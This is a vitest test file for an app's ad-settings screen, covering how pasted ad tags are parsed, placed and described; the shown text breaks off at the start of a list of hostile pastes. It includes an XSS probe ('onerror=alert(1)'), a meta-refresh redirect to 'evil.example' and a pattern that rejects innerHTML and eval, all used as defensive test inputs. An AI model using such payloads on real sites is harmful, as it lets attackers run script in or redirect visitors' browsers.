// The Ads screen's pure part (src/renderer/lib/ads.ts). The rules are the websites' own module, site/scripts/lib/ads-config.mjs,
// imported by the app from ONE place: this test also keeps it that way. Keys, hosts and zones are the made-up ones of the
// websites' own fixtures, except where a tag's exact shape matters (their REAL list: public page tags).
import { describe, it, expect } from 'vitest';
import { readFileSync, readdirSync, statSync, existsSync } from 'node:fs';
import { join, relative } from 'node:path';
import { fileURLToPath } from 'node:url';
import { PLACEMENTS, PAGE_KINDS, SITE_PAGES, SIDE_ORDER, AMOUNTS, VIDEO_LIMITS, POOL_MAX, VERIFY_MAX, OTHER_SIZES, adsDefaults, checkAds, checkForSite, inTextCount, layoutOf, unitFor } from '@site/ads-config.mjs';
import {
  ADS_TEXT, PAGE_INFO, PLACEMENT_INFO, DEVICE_INFO, SPOT_INFO, SIDE_INFO, AUTO_INFO, VIDEO_INFO, AUTO_ORDER, AMOUNT_ORDER, VIDEO_NUMBERS, SAMPLE_WORDS, NO_SIZE,
  asAds, asAdsGroup, asAdsSaved, emptyAds, sameAds, listed, pagesOf, placementsOf, plannedPages, stateLine, stillOff, todo, turnOn, factsOf, adName, idOf, fitting, standsOf, countOn, standName,
  usage, useLine, missing, addAd, removeAd, removeText, replaceTag, addCheck, removeCheck, readCheck, startManual, startAuto, earlierUnits, setPlace, amountLine, toggleSpot, stepSide, spotsOf, sideLine,
  sentence, readAd, makeAd, fitsLine, readAuto, makePageTag, readVideo, setAuto, setVideo, videoNumber, rangeText, partOf, fieldErrors, localErrors, errorsByPart,
  type Ads, type Amount, type AutoTag, type Device, type PageKind, type Placement, type ReadAd, type Unit, type VideoTag,
} from '../src/renderer/lib/ads';

const ROOT = fileURLToPath(new URL('..', import.meta.url));
const { REAL, fullSetting, AB, CB, AN, OTHER, OTHER_PAGE, POP, BAR, TAG, VAST, KEY } = (await import(fileURLToPath(new URL('../site/scripts/tests/fixtures/ads-setting.mjs', import.meta.url)))) as {
  REAL: Record<string, string> & { bannerOf(key: string, w: number, h: number): string; others: [string, number, number][] };
  fullSetting(): Ads;
  AB(w?: number, h?: number, host?: string, path?: string): Unit;
  CB(w?: number, h?: number): Unit;
  OTHER(w?: number, h?: number, name?: string): Unit;
  AN: Unit; OTHER_PAGE: AutoTag; POP: AutoTag; BAR: AutoTag; TAG: AutoTag; VAST: VideoTag; KEY: string;
};
const NO_WORDS = /\bcodes?\b|\bsorry\b|\bplease\b|!/i;
/** A setting with these ads, on for these pages. */
const withAds = (pool: Unit[], pages: PageKind[] = ['post', 'home', 'listing'], more: Partial<Ads> = {}): Ads => {
  const a = emptyAds();
  for (const k of pages) a.pages[k] = true;
  return { ...a, on: true, pool, ...more };
};
const FIVE = [AB(320, 50), AB(728, 90), AB(300, 250), CB(300, 250), AB(160, 600)];
const EXO = `<script async type="application/javascript" src="https://a.example.net/ad-provider.js"></script>
<ins class="eas6a97888e2" data-zoneid="5000000"></ins>
<script>(AdProvider = window.AdProvider || []).push({"serve": {}});</script>`;
const FRAME = (w: number, h: number) => `<iframe src="https://c.example.net/frame.php?z=12" width="${w}" height="${h}" scrolling="no"></iframe>`;
const okAd = (r: ReadAd) => { if (!r.ok) throw new Error(r.reason); return r; };

describe('one module, imported from one place', () => {
  const files = (dir: string): string[] => readdirSync(dir).flatMap((n) => {
    const p = join(dir, n);
    return statSync(p).isDirectory() ? files(p) : /\.(ts|svelte|mjs|js)$/.test(n) ? [p] : [];
  });
  it('only lib/ads.ts imports ads-config.mjs, straight from the website (no copy lives in the app)', () => {
    const all = files(join(ROOT, 'src'));
    expect(all.filter((f) => /ads-config/.test(f.split('/').pop()!))).toEqual([]);
    const importers = all.filter((f) => /from\s+'[^']*ads-config\.mjs'/.test(readFileSync(f, 'utf8'))).map((f) => relative(ROOT, f).split('\\').join('/'));
    expect(importers).toEqual(['src/renderer/lib/ads.ts']);
    expect(existsSync(join(ROOT, 'site/scripts/lib/ads-config.mjs'))).toBe(true);
  });
  it('no part of the screen draws pasted text as markup, frames it or runs it, and none imports zod', () => {
    const mine = [join(ROOT, 'src/renderer/screens/Ads.svelte'), join(ROOT, 'src/renderer/lib/ads.ts'), ...files(join(ROOT, 'src/renderer/components/ads'))];
    expect(mine.length).toBeGreaterThan(6);
    for (const f of mine) {
      const src = readFileSync(f, 'utf8').split('\n').filter((l) => !/^\s*(\/\/|\*|\/\*|<!--)/.test(l)).join('\n');
      expect(src, f).not.toMatch(/\{@html|innerHTML|insertAdjacentHTML|<iframe|<webview|srcdoc|createElement\(|\beval\(|new Function|from 'zod'/);
    }
  });
  it('every place, page, format and number of the module has its words here', () => {
    expect(Object.keys(PAGE_INFO).sort()).toEqual([...PAGE_KINDS].sort());
    expect(Object.keys(PLACEMENT_INFO)).toEqual(Object.keys(PLACEMENTS));
    expect(Object.keys(AUTO_INFO)).toEqual([...AUTO_ORDER]);
    expect(Object.keys(ADS_TEXT.amounts)).toEqual([...AMOUNT_ORDER]);
    expect([...AMOUNT_ORDER]).toEqual(Object.keys(AMOUNTS));
    expect(Object.keys(VIDEO_INFO)).toEqual([...VIDEO_NUMBERS]);
  });
});

describe('what each kind of website offers', () => {
  it('the wildlife website has no past papers part; every other page is there', () => {
    expect(pagesOf('mayobe')).toEqual(PAGE_KINDS);
    expect(pagesOf('wildlife')).toEqual((SITE_PAGES as Record<string, string[]>).wildlife);
    expect(pagesOf('wildlife')).not.toContain('papers');
    expect(pagesOf(null)).toEqual(PAGE_KINDS);
    expect(placementsOf('mayobe')).toEqual(Object.keys(PLACEMENTS));
    expect(placementsOf('wildlife').some((p) => p.startsWith('papers'))).toBe(false);
    expect(placementsOf('wildlife', 'post')).toEqual(['postTop', 'postText', 'postEnd', 'sideTop', 'sideMiddle', 'sideLow', 'sideEnd']);
    expect(placementsOf('mayobe', 'papers')).toEqual(['papersTop', 'papersEnd']);
  });
});

describe('the state in one sentence, and what is left to do', () => {
  it('reads like the contract says', () => {
    expect(stateLine(emptyAds())).toBe('Off');
    expect(stateLine(withAds(FIVE))).toBe('On. 5 ads, Balanced, on posts, home and lists.');
    expect(stateLine(withAds([AB()], ['post'], { amount: 'light' }))).toBe('On. 1 ad, Light, on posts.');
    expect(stateLine(startManual(withAds(FIVE, ['post', 'papers'])))).toBe('On. 5 ads, placed by you, on posts and past papers.');
  });
  it('says what keeps ads away, and what else is on', () => {
    expect(stateLine(withAds([]))).toBe('On, but there is no ad yet.');
    expect(stateLine(withAds(FIVE, []))).toBe('On, but no kind of page has ads yet.');
    const a = withAds(FIVE, ['post']);
    a.auto.popunder = { on: true, tag: POP };
    a.video = { ...a.video, on: true, tag: VAST };
    expect(stateLine(a)).toBe('On. 5 ads, Balanced, on posts. Also on: Popunder and video adverts.');
    expect(stateLine({ ...a, pool: [] })).toBe('On. Popunder, video adverts, on posts.');
  });
  it('a page kind this website does not have is not named', () => {
    expect(stateLine(withAds(FIVE, ['post', 'papers']), 'wildlife')).toBe('On. 5 ads, Balanced, on posts.');
  });
  it('a switch that is not saved yet is not called live', () => {
    expect(stateLine(withAds(FIVE, ['post']), 'mayobe', false)).toBe('On after you save. 5 ads, Balanced, on posts.');
    expect(stateLine({ ...withAds(FIVE), on: false }, 'mayobe', true)).toBe('Off after you save');
  });
  it('the three steps, and Turn on does two of them', () => {
    const a = emptyAds();
    expect(todo(a)).toEqual([{ id: 'add', done: false }, { id: 'pages', done: false }, { id: 'on', done: false }]);
    const b = turnOn({ ...a, pool: FIVE }, true, 'mayobe');
    expect(todo(b, 'mayobe').every((x) => x.done)).toBe(true);
    expect(b.pages).toEqual({ post: true, home: true, listing: true, page: true, papers: true, legal: false });
    expect(turnOn(a, true, 'wildlife').pages.papers).toBe(false); // the server refuses a page kind the website does not have
    expect(checkForSite(turnOn(a, true, 'wildlife'), 'wildlife')).toEqual({});
    expect(a.pages.post).toBe(false); // the setting it was given is not touched
  });
  it('Turn on keeps the pages the owner chose, and Turn off forgets nothing', () => {
    const a = turnOn(withAds(FIVE, ['post'], { on: false }), true, 'mayobe');
    expect(plannedPages(a)).toEqual(['post']);
    expect(turnOn(a, false).pages).toEqual(a.pages);
    // an ad that appears by itself is an ad too
    const pop = emptyAds();
    pop.auto.autotag = { on: true, tag: TAG };
    expect(todo(pop)[0].done).toBe(true);
  });
});

describe('an ad in words', () => {
  it('the platform, the kind and a short id; never the pasted text', () => {
    expect(factsOf(AB(320, 50))).toEqual({ platform: 'Adsterra', kind: '320x50', id: `…${KEY.slice(-6)}` });
    expect(factsOf(AN)).toEqual({ platform: 'Adsterra', kind: 'Native banner', id: `…${KEY.slice(-6)}` });
    expect(factsOf(CB(300, 250))).toEqual({ platform: 'Adcash', kind: '300x250', id: 'zone 1234567' });
    expect(factsOf(OTHER(300, 250))).toEqual({ platform: 'ExoClick', kind: '300x250', id: 'a.example.net' });
    expect(factsOf(POP)).toEqual({ platform: 'Adsterra', kind: 'Popunder', id: '…abcdef' });
    expect(factsOf(OTHER_PAGE)).toEqual({ platform: 'Monetag', kind: 'page-wide tag', id: 'b.example.net' });
    expect([AB(), AN, CB(), OTHER(728, 90), BAR, TAG, OTHER_PAGE].map(adName)).toEqual(['Adsterra 300x250', 'Adsterra native banner', 'Adcash 300x250', 'ExoClick 728x90', 'Adsterra Social Bar', 'Adcash AutoTag', 'Monetag page-wide tag']);
  });
});

describe('the drawing asks the website\'s own rules', () => {
  const PAGES: PageKind[] = [...(PAGE_KINDS as PageKind[])];
  it('every box holds exactly what unitFor answers, for every page, screen, amount and layout', () => {
    for (const amount of AMOUNT_ORDER) for (const layout of ['auto', 'manual'] as const) {
      const base = withAds([...FIVE, AN], PAGES, { amount });
      const ads = layout === 'manual' ? startManual(base) : base;
      for (const page of PAGES) for (const device of ['phone', 'desktop'] as const) for (const s of standsOf(ads, page, device)) {
        const i = Number(s.key.split('-')[1]);
        expect(s.unit, `${amount} ${layout} ${page} ${device} ${s.key}`).toEqual(unitFor(ads, s.place, device, i));
      }
    }
  });
  it('and no place the website fills is left out', () => {
    for (const amount of AMOUNT_ORDER) {
      const ads = withAds([...FIVE, AN], PAGES, { amount });
      for (const p of Object.keys(PLACEMENTS) as Placement[]) for (const device of ['phone', 'desktop'] as Device[]) {
        const times = p === 'postText' ? inTextCount(SAMPLE_WORDS, amount) : p === 'homeMid' ? 3 : 1;
        const real = Array.from({ length: times }, (_, i) => unitFor(ads, p, device, i)).filter(Boolean).length;
        const drawn = standsOf(ads, (PLACEMENTS as Record<string, { page: PageKind }>)[p].page, device).filter((s) => s.place === p && s.unit).length;
        expect(drawn, `${amount} ${p} ${device}`).toBe(real);
      }
    }
  });
  it('the amount changes the drawing of a post of 1,200 words', () => {
    const at = (amount: Amount) => standsOf(withAds(FIVE, ['post'], { amount }), 'post', 'desktop').map((s) => s.place);
    expect(at('light').filter((p) => p === 'postText')).toHaveLength(1);
    expect(at('light')).not.toContain('postTop');
    expect(at('balanced').filter((p) => p === 'postText')).toHaveLength(4);
    expect(at('balanced')[0]).toBe('postTop');
    expect(at('more').filter((p) => p === 'postText')).toHaveLength(5);
  });
  it('two networks with the same size share a page', () => {
    const inText = standsOf(withAds(FIVE), 'post', 'phone').filter((s) => s.place === 'postText').map((s) => s.unit!.network);
    expect(new Set(inText)).toEqual(new Set(['adsterra', 'adcash']));
  });
  it('a place the amount wants and no ad fits is drawn empty; a place outside the amount is not drawn', () => {
    const stands = standsOf(withAds([AB(300, 250)]), 'post', 'desktop');
    expect(stands.find((s) => s.place === 'postTop')!.unit).toBeNull();
    expect(standsOf(withAds([AB(300, 250)], ['post'], { amount: 'light' }), 'post', 'desktop').some((s) => s.place === 'postTop')).toBe(false);
    expect(countOn(stands)).toBe(stands.length - 1);
  });
  it('a side spot is drawn only while it is on', () => {
    const ads = withAds(FIVE, ['post'], { side: { phone: [], desktop: ['top'] } });
    expect(standsOf(ads, 'post', 'desktop').filter((s) => s.place.startsWith('side')).map((s) => s.place)).toEqual(['sideTop']);
    expect(standsOf(ads, 'post', 'phone').filter((s) => s.place.startsWith('side'))).toEqual([]);
    expect(standsOf(startManual(ads), 'post', 'desktop').filter((s) => s.place.startsWith('side')).map((s) => s.place)).toEqual(['sideTop']);
  });
  it('a native banner that stands once leaves no empty box behind it', () => {
    const ads = startManual(withAds([AN], ['home']));
    expect(standsOf(ads, 'home', 'phone').filter((s) => s.place === 'homeMid')).toHaveLength(1);
  });
  it('a screen reader hears the place, the screen and the ad', () => {
    const [top, first] = standsOf(withAds(FIVE), 'post', 'desktop');
    expect(standName(top)).toBe('Strip above the text, large displays: Adsterra 728x90');
    expect(standName(first)).toBe('In the text, 1 of 4, large displays: Adcash 300x250');
    expect(standName(standsOf(withAds([AB()]), 'post', 'phone')[0])).toBe('Strip above the text, phones: no ad');
  });
});

describe('in how many places an ad stands, and what is missing', () => {
  it('counts the places of the pages that are on, a repeated place once', () => {
    const ads = withAds([AB(728, 90)], ['post', 'home', 'listing']);
    const use = usage(ads).get(idOf(AB(728, 90)))!;
    // large displays only: the three strips, after a post, between the home page's sections, after the cards
    expect(use).toEqual({ phone: 0, desktop: 6 });
    expect(useLine(ads, AB(728, 90), use)).toEqual({ line: 'In 6 places', detail: 'All on large displays' });
    expect(useLine({ ...ads, on: false }, AB(728, 90), use).line).toBe('Ready for 6 places');
    expect(useLine(ads, AB(728, 90), use, 'mayobe', false).line).toBe('Ready for 6 places'); // turned on here, not saved yet
    expect(useLine(ads, AB(), { phone: 2, desktop: 4 }).detail).toBe('4 on large displays, 2 on phones');
    expect(useLine(ads, AB(), { phone: 1, desktop: 0 })).toEqual({ line: 'In 1 place', detail: 'On phones' });
  });
  it('before a page is on, it counts the ones Turn on will switch on', () => {
    const ads = { ...emptyAds(), pool: [AB()] };
    expect(usage(ads, 'mayobe').get(idOf(AB()))!.phone).toBeGreaterThan(3);
    expect(useLine(ads, AB(), usage(ads, 'mayobe').get(idOf(AB())), 'mayobe').line).toMatch(/^Ready for \d+ places$/);
  });
  it('an ad that stands nowhere says why', () => {
    const ads = withAds([AB(300, 250), AB(468, 60)], ['page']);
    const none = { phone: 0, desktop: 0 };
    expect(useLine(ads, AB(468, 60), none)).toEqual({ line: 'Not in any place', detail: 'Other ads fit those places better' });
    expect(useLine(ads, AB(160, 600), none).detail).toBe('No page with ads has a place this size');
    expect(useLine(startManual(ads), AB(468, 60), none).detail).toBe('Choose a place for it on the drawing');
  });
  it('advice names only the places no ad fits, one sentence for each size and screen', () => {
    expect(missing(emptyAds())).toEqual([]); // nothing to advise before the first ad
    expect(missing(withAds([AB(300, 250)], ['post']))).toEqual([
      'No ad fits the strip at the top of posts on large displays. A 728x90 would.',
      'No ad fits the strip at the top of posts on phones. A 320x50 or a 300x100 would.',
    ]);
    expect(missing(withAds([AB(300, 250)]))).toContain('No ad fits the strip at the top of posts, home and lists on large displays. A 728x90 would.');
    expect(missing(withAds([AB(300, 250), AB(728, 90), CB(300, 100)]))).toEqual([]);
    expect(missing(withAds([AB(300, 250)], ['post'], { amount: 'light' }))).toEqual([]); // Light has no strip
    expect(missing(withAds([AB(728, 90)], ['post']))).toContain('No ad fits the text of posts or the sidebar on large displays. A 300x250 would.');
  });
  it('a place the owner left empty by hand is not called missing', () => {
    const ads = setPlace(startManual(withAds([AB(300, 250), AB(728, 90), CB(300, 100)])), 'postEnd', 'phone', null);
    expect(missing(ads)).toEqual([]);
  });
});

describe('the list of ads', () => {
  it('takes an ad once, says when it is there already, and stops at the module\'s number', () => {
    const one = addAd(emptyAds(), AB());
    expect(one.ok && one.ads.pool).toEqual([AB()]);
    if (!one.ok) return;
    expect(addAd(one.ads, AB())).toEqual({ ok: false, reason: 'This ad is already in your list.' });
    const cash = addAd(one.ads, CB(300, 250));
    expect(cash.ok && addAd(cash.ads, CB(728, 90))).toEqual({ ok: false, reason: 'This zone is already in your list as 300x250. Remove that one first.' });
    const many = Array.from({ length: POOL_MAX }, (_, i) => ({ ...(CB() as Extract<Unit, { network: 'adcash' }>), zone: String(100000 + i) }));
    expect(addAd({ ...emptyAds(), pool: many }, AB())).toEqual({ ok: false, reason: `The list is full: ${POOL_MAX} ads at most.` });
    expect(addAd(emptyAds(), AB(970, 250))).toMatchObject({ ok: false });
  });
  it('removing an ad empties every place that was given it, and no other', () => {
    const ads = startManual(withAds(FIVE));
    const gone = removeAd(ads, idOf(AB(300, 250)));
    expect(gone.pool).toHaveLength(4);
    expect(JSON.stringify(gone.units)).not.toContain('"width":300,"height":250,"zone":"x"');
    for (const [p, pair] of Object.entries(gone.units)) for (const d of ['phone', 'desktop'] as const) {
      const before = ads.units[p as Placement][d];
      expect(pair[d], `${p} ${d}`).toEqual(before && idOf(before) === idOf(AB(300, 250)) ? null : before);
    }
    expect(checkAds(gone).ok).toBe(true);
    expect(ads.pool).toHaveLength(5); // the setting it was given is not touched
  });
  it('a new tag takes the old one\'s spot in the list and every place it was given; nothing else moves', () => {
    const newer = REAL.bannerOf('c'.repeat(32), 300, 250);
    for (const ads of [withAds(FIVE), startManual(withAds(FIVE))]) {
      const before = JSON.stringify(ads);
      const r = replaceTag(ads, idOf(FIVE[2]), newer);
      if (!r.ok) throw new Error(r.reason);
      expect(r.unit).toMatchObject({ network: 'adsterra', key: 'c'.repeat(32), width: 300, height: 250 });
      expect(r.ads.pool).toEqual(FIVE.map((u, i) => (i === 2 ? r.unit : u)));
      for (const [p, pair] of Object.entries(r.ads.units)) for (const d of ['phone', 'desktop'] as const) {
        const was = ads.units[p as Placement][d];
        expect(pair[d], `${p} ${d}`).toEqual(was && idOf(was) === idOf(FIVE[2]) ? r.unit : was);
      }
      expect(checkAds(r.ads).ok).toBe(true);
      expect(JSON.stringify(ads)).toBe(before);
    }
  });
  it('the same key at a new address is a new tag', () => {
    const old = readAd(REAL.bannerOf(KEY, 300, 250), 'adsterra');
    if (!old.ok || old.kind !== 'ready') throw new Error('not read');
    const r = replaceTag(withAds([old.unit]), idOf(old.unit), REAL.bannerOf(KEY, 300, 250).replace(/https:\/\/[^/]+\//, 'https://new.example.com/'));
    expect(r.ok && r.unit).toEqual({ ...old.unit, host: 'new.example.com' });
  });
  it('an Adcash tag keeps the size of the ad it replaces, and another platform\'s keeps its name', () => {
    const zone = "<script>aclib.runBanner({ zoneId: '9999999' });</script>";
    const cash = replaceTag(withAds(FIVE), idOf(FIVE[3]), zone);
    expect(cash.ok && cash.unit).toEqual({ network: 'adcash', format: 'banner', zone: '9999999', width: 300, height: 250 });
    expect(replaceTag(withAds([AB(320, 50)]), idOf(AB(320, 50)), zone)).toEqual({ ok: false, reason: 'Adcash has no 320x50. Add this tag as a new ad instead.' });
    expect(replaceTag(withAds([AN]), idOf(AN), zone)).toEqual({ ok: false, reason: 'This tag is for a banner, and the ad you are replacing has no fixed size. Add it as a new ad instead.' });
    const other = OTHER(300, 250);
    const r = replaceTag(withAds([other]), idOf(other), EXO);
    expect(r.ok && r.unit).toMatchObject({ network: 'other', name: (other as Extract<Unit, { network: 'other' }>).name, width: 300, height: 250 });
  });
  it('refuses another size, the same tag, an ad that is in the list, a tag of another part and anything unreadable', () => {
    const ads = withAds([...FIVE, { ...CB(300, 250), zone: '9999999' } as Unit]);
    const id = idOf(FIVE[2]);
    const why = (text: string, at = id) => { const r = replaceTag(ads, at, text); return r.ok ? 'taken' : r.reason; };
    expect(why(REAL.bannerOf('c'.repeat(32), 728, 90))).toBe('This tag is for a 728x90, and the ad you are replacing is a 300x250. Add it as a new ad instead.');
    expect(why("<script>aclib.runBanner({ zoneId: '9999999' });</script>")).toBe('This ad is already in your list.');
    expect(why("<script>aclib.runBanner({ zoneId: '9999999' });</script>", idOf(ads.pool[5]))).toBe('This is the tag the ad has now.');
    expect(why("<script>aclib.runAutoTag({ zoneId: 'abcde12345' });</script>")).toContain('This is an Adcash AutoTag tag');
    for (const bad of ['hello', '<img src=x onerror=alert(1)>', '']) expect(why(bad)).not.toBe('taken');
    expect(why('hello')).not.toMatch(NO_WORDS);
    expect(why(REAL.bannerOf('c'.repeat(32), 300, 250), 'gone')).toBe('This ad is no longer in your list.');
  });
  it('the question says what happens to the places', () => {
    const ads = withAds(FIVE);
    expect(removeText(ads, { phone: 2, desktop: 1 })).toBe('It stands in 3 places. Your other ads take over the places they fit.');
    expect(removeText(startManual(ads), { phone: 1, desktop: 0 })).toBe('It stands in 1 place. That place becomes empty until you choose another ad.');
  });
  it('site check lines: read, kept once, removed on their own', () => {
    const r = readCheck('<meta name="monetag" content="f3b1c2d4e5f60718293a4b5c6d7e8f90" />');
    expect(r).toEqual({ ok: true, line: { name: 'monetag', content: 'f3b1c2d4e5f60718293a4b5c6d7e8f90' } });
    if (!r.ok) return;
    const a = addCheck(emptyAds(), r.line);
    expect(a.ok && a.ads.verify).toEqual([r.line]);
    if (!a.ok) return;
    expect(addCheck(a.ads, r.line)).toEqual({ ok: false, reason: 'This line is already in your list.' });
    expect(removeCheck(a.ads, 0).verify).toEqual([]);
    const full = { ...emptyAds(), verify: Array.from({ length: VERIFY_MAX }, (_, i) => ({ name: `check${i}`, content: `abcdef${i}` })) };
    expect(addCheck(full, r.line)).toMatchObject({ ok: false });
    for (const bad of ['', 'monetag', '<meta name="robots" content="noindex1">', '<meta http-equiv="refresh" content="0;url=https://evil.example">', '<script>1</script>']) {
      const x = readCheck(bad);
      expect(x.ok, bad).toBe(false);
      expect(!x.ok && x.reason).not.toMatch(NO_WORDS);
    }
  });
});

describe('automatic, or place by place', () => {
  it('"I choose" starts from the automatic layout, so the website stays the same until a place is changed', () => {
    const auto = withAds(FIVE, [...(PAGE_KINDS as PageKind[])]);
    const own = startManual(auto, 'mayobe');
    expect(own.layout).toBe('manual');
    expect(own.units).toEqual(layoutOf(auto));
    expect(checkAds(own).ok).toBe(true);
    // each place on its own (not a repeated one, which takes turns only in Automatic) shows the same ad as before
    for (const page of PAGE_KINDS as PageKind[]) for (const d of ['phone', 'desktop'] as const) for (const s of standsOf(auto, page, d)) if (s.key.endsWith('-0')) expect(unitFor(own, s.place, d), s.key).toEqual(s.unit);
  });
  it('on a website without past papers those places stay empty (its server refuses them)', () => {
    const own = startManual(withAds(FIVE), 'wildlife');
    expect(own.units.papersTop).toEqual({ phone: null, desktop: null });
    expect(own.units.postTop.phone).toEqual(AB(320, 50));
    expect(checkForSite(own, 'wildlife')).toEqual({});
  });
  it('one place can be changed or emptied, and only ads of the list that fit are offered', () => {
    const own = startManual(withAds(FIVE));
    expect(fitting(own, 'postTop', 'desktop')).toEqual([AB(728, 90)]);
    expect(fitting(own, 'postText', 'phone')).toEqual([AB(320, 50), AB(300, 250), CB(300, 250)]);
    const changed = setPlace(own, 'postText', 'phone', CB(300, 250));
    expect(standsOf(changed, 'post', 'phone').filter((s) => s.place === 'postText').every((s) => s.unit?.network === 'adcash')).toBe(true);
    expect(changed.units.postEnd).toEqual(own.units.postEnd);
    expect(setPlace(own, 'postTop', 'phone', null).units.postTop.phone).toBeNull();
  });
  it('the owner\'s earlier places can be brought back, without an ad that has left the list', () => {
    const own = setPlace(startManual(withAds(FIVE)), 'postText', 'phone', AB(320, 50));
    expect(earlierUnits(emptyAds())).toBeNull();
    expect(earlierUnits(startManual(withAds(FIVE)))).toBeNull(); // the same as Automatic: nothing to bring back
    expect(earlierUnits(startAuto(own))!.postText.phone).toEqual(AB(320, 50));
    expect(earlierUnits(removeAd(startAuto(own), idOf(AB(320, 50))))?.postText.phone ?? null).toBeNull();
  });
  it('each amount in plain numbers, from the module', () => {
    expect(amountLine('light')).toBe('No strip at the top, 1 ad in the text of a 1,200-word post, up to 3 in a longer one.');
    expect(amountLine('balanced')).toBe('A strip at the top, 4 ads in the text of a 1,200-word post, up to 6 in a longer one.');
    expect(amountLine('more')).toBe('A strip at the top, 5 ads in the text of a 1,200-word post, up to 8 in a longer one.');
    expect(amountLine('balanced', 'manual')).toBe('4 ads in the text of a 1,200-word post, up to 6 in a longer one. 2 between the sections of the home page.');
  });
});

describe('the side column: how many, and where', () => {
  it('the stepper takes the next free spot of the module\'s order and gives the last one back', () => {
    for (const d of ['desktop', 'phone'] as const) {
      const order = (SIDE_ORDER as Record<Device, string[]>)[d];
      let a: Ads = { ...emptyAds(), side: { phone: [], desktop: [] } };
      for (let n = 1; n <= 4; n++) {
        a = stepSide(a, d, 1);
        expect(a.side[d]).toEqual(order.slice(0, n));
        expect(spotsOf(a, d).filter((s) => s.on)).toHaveLength(n);
      }
      expect(stepSide(a, d, 1).side[d]).toHaveLength(4);
      for (let n = 3; n >= 0; n--) {
        a = stepSide(a, d, -1);
        expect(a.side[d]).toEqual(order.slice(0, n));
      }
      expect(stepSide(a, d, -1).side[d]).toEqual([]);
    }
  });
  it('a spot pressed on the drawing and the stepper always agree, one screen never moves the other', () => {
    let a = emptyAds(); // desktop: top, end
    a = toggleSpot(a, 'desktop', 'low');
    expect(a.side).toEqual({ phone: ['middle'], desktop: ['top', 'end', 'low'] });
    expect(sideLine(a, 'desktop')).toBe('3 ads: top, low and end.');
    a = stepSide(a, 'desktop', 1); // the free one
    expect(a.side.desktop).toEqual(['top', 'end', 'middle', 'low']);
    a = toggleSpot(toggleSpot(a, 'desktop', 'top'), 'desktop', 'end');
    expect(sideLine(a, 'desktop')).toBe('2 ads: middle and low.');
    expect(stepSide(a, 'desktop', -1).side.desktop).toEqual(['middle']);
    expect(sideLine({ ...a, side: { phone: [], desktop: [] } }, 'phone')).toBe('No ads in the sidebar.');
    expect(toggleSpot(toggleSpot(emptyAds(), 'desktop', 'top'), 'desktop', 'top')).toEqual(emptyAds()); // off and on again is no change
    expect(checkAds(a).ok).toBe(true);
  });
  it('each spot has a name with its state, and shows the ad that stands there', () => {
    const spots = spotsOf(withAds(FIVE), 'desktop');
    expect(spots.map((s) => s.name)).toEqual(['Sidebar, top spot, large displays, on', 'Sidebar, middle spot, large displays, off', 'Sidebar, low spot, large displays, off', 'Sidebar, end spot, large displays, on']);
    expect(spots[0].unit).toEqual(unitFor(withAds(FIVE), 'sideTop', 'desktop'));
    expect(spots[1].unit).toBeNull();
    expect(spotsOf(withAds(FIVE), 'phone')[1].name).toBe('Sidebar, middle spot, phones, on');
  });
});

describe('a pasted tag', () => {
  it('an Adsterra banner and native banner are whole ads; either of the two platforms may be chosen', () => {
    for (const p of ['adsterra', 'adcash', 'other'] as const) {
      expect(readAd(REAL.banner, p)).toMatchObject({ ok: true, kind: 'ready', unit: { network: 'adsterra', format: 'banner', width: 320, height: 50 } });
      expect(readAd(REAL.native, p)).toMatchObject({ ok: true, kind: 'ready', unit: { format: 'native' } });
    }
  });
  it('an Adcash banner asks for its size', () => {
    const r = okAd(readAd(REAL.adcashBanner, 'adsterra'));
    expect(r).toMatchObject({ kind: 'adcash', zone: '12594038' });
    expect(makeAd(r, {})).toEqual({ ok: false, field: 'size', reason: 'Choose the size.' });
    expect(makeAd(r, { size: '999x1' })).toMatchObject({ ok: false, field: 'size' });
    expect(makeAd(r, { size: '320x50' })).toMatchObject({ ok: false }); // Adcash has none
    expect(makeAd(r, { size: '300x100' })).toEqual({ ok: true, unit: { network: 'adcash', format: 'banner', zone: '12594038', width: 300, height: 100 } });
  });
  it('another platform: its name, its size when the tag does not say it, and only parts are kept', () => {
    const r = okAd(readAd(EXO, 'other'));
    expect(r).toMatchObject({ kind: 'other', size: '', pageWide: false });
    if (r.kind !== 'other') return;
    expect(r.sizes).toEqual(OTHER_SIZES);
    expect(makeAd(r, { size: '300x250' })).toEqual({ ok: false, field: 'name', reason: 'Write the name of the platform.' });
    expect(makeAd(r, { name: 'Adsterra', size: '300x250' })).toMatchObject({ ok: false, field: 'name' });
    expect(makeAd(r, { name: 'ExoClick' })).toMatchObject({ ok: false, field: 'size' });
    const made = makeAd(r, { name: ' ExoClick ', size: '300x250' });
    expect(made).toEqual({ ok: true, unit: { network: 'other', format: 'banner', name: 'ExoClick', width: 300, height: 250, parts: [
      { el: 'script', src: 'https://a.example.net/ad-provider.js', attrs: { async: '', type: 'application/javascript' } },
      { el: 'ins', attrs: { class: 'eas6a97888e2', 'data-zoneid': '5000000' } },
      { el: 'push', list: 'AdProvider', value: { serve: {} } },
    ] } });
    expect(made.ok && addAd(emptyAds(), made.unit).ok).toBe(true);
    expect(makeAd(r, { name: 'ExoClick', size: NO_SIZE })).toMatchObject({ ok: true, unit: { format: 'native', name: 'ExoClick' } });
  });
  it('a size the tag says itself is taken; one no place can hold is refused with the sizes that work', () => {
    const r = okAd(readAd(FRAME(300, 250), 'other'));
    expect(r).toMatchObject({ size: '300x250', sizes: [] });
    expect(makeAd(r, { name: 'Dev Ads' })).toMatchObject({ ok: true, unit: { width: 300, height: 250 } });
    expect(readAd(FRAME(970, 250), 'other')).toMatchObject({ ok: false, reason: 'This ad is 970x250, and no place takes that size. Ask the platform for a 300x250, 728x90, 320x50 or 160x600.' });
  });
  it('a tag that is only a script is called page-wide', () => {
    expect(readAd('<script src="https://b.example.net/tag.min.js" data-zone="9999999" async></script>', 'other')).toMatchObject({ ok: true, pageWide: true });
  });
  it('a tag for another part says which one, and another platform\'s tag is offered to be read as one', () => {
    expect(readAd(REAL.adcashAutoTag, 'adcash')).toEqual({ ok: false, part: 'auto', reason: 'This is an Adcash AutoTag tag. It belongs under “Formats that appear by themselves”.' });
    for (const p of ['adsterra', 'other'] as const) expect(readAd(REAL.popunder, p)).toMatchObject({ ok: false, part: 'auto', reason: expect.stringContaining('Popunder or Social Bar') });
    expect(readAd('https://youradexchange.com/video/select.php?r=12594734', 'adcash')).toMatchObject({ ok: false, part: 'video' });
    expect(readAd(EXO, 'adsterra')).toEqual({ ok: false, reason: 'This is not an Adsterra or Adcash tag.', asOther: true });
  });
  it('a hostile paste is refused with a plain reason, and nothing of it is kept', () => {
    const hostile = [
